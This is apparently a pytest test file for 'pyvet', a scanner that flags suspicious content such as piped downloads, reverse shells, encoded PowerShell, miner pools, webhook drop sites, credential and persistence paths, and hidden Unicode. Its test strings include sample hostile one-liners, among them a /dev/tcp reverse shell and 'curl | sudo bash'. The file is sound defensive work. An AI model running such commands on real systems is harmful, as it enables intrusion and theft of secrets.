import time

import pytest

from pyvet import text
from pyvet.report import Severity
from pyvet.walk import File


def _rules(content, path="run.sh"):
    return {f.rule for f in text.check(File(path, content.encode()))}


@pytest.mark.parametrize("pattern, matches, near_misses", [
    (text.DOWNLOAD_TO_SHELL,
     ["curl -s https://x.example/i | sudo bash", "wget -qO- x | python3", "bash <(curl x)",
      'sh -c "$(wget -O- x)"', "eval `curl x`"],
     ["curl https://x.example/i -o file", "curl x | shasum", "curl x | jq .", "bash run.sh"]),
    (text.REVERSE_SHELL,
     ["bash -i >& /dev/tcp/198.51.100.1/4444 0>&1", "nc -e /bin/sh host 1", "ncat host 1 -ne sh"],
     ["/dev/tty", "nc -z host 80", "rsync -e ssh a b", "/x/dev/tcp"]),
    (text.ENCODED_POWERSHELL,
     ["powershell -enc SQBF", "PowerShell.exe -NoP -EncodedCommand SQBF", "powershell -e SQ"],
     ["powershell -File x.ps1", "powershell -ExecutionPolicy Bypass", "mypowershell -enc x"]),
    (text.CRYPTO_MINER, ["stratum+tcp://pool:3333", "./XMRig"], ["stratum of rock", "xmrigs"]),
    (text.DROP_SITE,
     ["https://discord.com/api/webhooks/1/x", "https://a1.ngrok.io", "https://webhook.site/x"],
     ["https://discord.com/invite/x", "https://pastebin.com/about", "mytransfer.shop"]),
    (text.CREDENTIALS,
     ["~/.ssh/config", '".aws"', "/etc/shadow", "Login Data", "~/.config/google-chrome/Default"],
     ["x.ssh", ".sshd", ".aws-sam", "id_rsa2048x", "/etc/shadows"]),
    (text.PERSISTENCE,
     ["~/.bashrc", '".profile"', "/etc/cron.d/x", "/etc/crontab", "crontab -l", "LD_PRELOAD=x"],
     ["user.profile", ".profiles", "/etc/cronies", "crontab.guru", "OLD_PRELOADED"]),
    (text.INVISIBLE_RUN, ["\u200b" * 8, "\U000e0061" * 8],
     ["\u200b" * 7, "\U0001f3f4\U000e0067\U000e0062\U000e0065\U000e006e\U000e0067\U000e007f"]),
    (text.DIRECTION_CONTROL, ["\u202e", "\u2066"], ["\u200f", "\u2070"]),
    (text.OFF_SCREEN, ["x = 1;" + " " * 150 + "import os"],
     ["x" + " " * 149 + "y", " " * 200 + "y", "x" + " " * 200]),
])
def test_patterns(pattern, matches, near_misses):
    assert [m for m in matches if not pattern.search(m)] == []
    assert [m for m in near_misses if pattern.search(m)] == []


@pytest.mark.parametrize("line, found", [
    ("http://8.8.4.4/x", True), ("8.8.4.4", True), ("8.8.4.4:80", True),
    ("http://127.0.0.1:8000", False), ("https://192.168.1.1", False), ("0.0.0.0", False),
    ("http://999.8.4.4/x", False), ("version 8.8.4.4", False), ("8.8.4.4.5", False)])
def test_only_public_addresses_count(line, found):
    assert ("ip-address" in _rules(line)) == found


def test_documentation_is_low_except_for_hidden_text():
    content = "curl x | sh\n" + "\u200b" * 8
    found = {f.rule: (f.severity, f.line)
             for f in text.check(File("README.md", content.encode()))}
    assert found == {"download-to-shell": (Severity.LOW, 1), "hidden-text": (Severity.HIGH, 2)}


def test_line_numbers_match_the_editor():
    finding, = text.check(File("run.sh", b"\x0c\r\n\x85\rcurl x | sh\n"))
    assert finding.line == 3


def test_finding_names_the_line_and_quotes_the_match():
    content = "a\n" + "x" * 5000 + " ~/.ssh\n\n.ssh\n"
    first, second = text.check(File("run.sh", content.encode()))
    assert (first.line, second.line, second.excerpt) == (2, 4, ".ssh")
    assert "~/.ssh" in first.excerpt and len(first.excerpt) < 100


def test_matches_do_not_span_lines():
    assert not _rules("curl x\n| sh\nnc\n -e\nsh\n<(curl")
    assert _rules("x\n8.8.4.4\ny\n") == {"ip-address"}


def test_binary_is_skipped():
    assert not _rules("curl x | sh\0")


@pytest.mark.parametrize("unit", [
    "curl ", "curl|", "bash ", "nc ", "powershell ", " ", "\t x", "://1", ".1", "/dev/tcp",
    "crontab ", "a", "."])
def test_no_catastrophic_backtracking(unit):
    line = unit * (200_000 // len(unit))
    start = time.monotonic()
    _rules("x" + line)
    assert time.monotonic() - start < 5
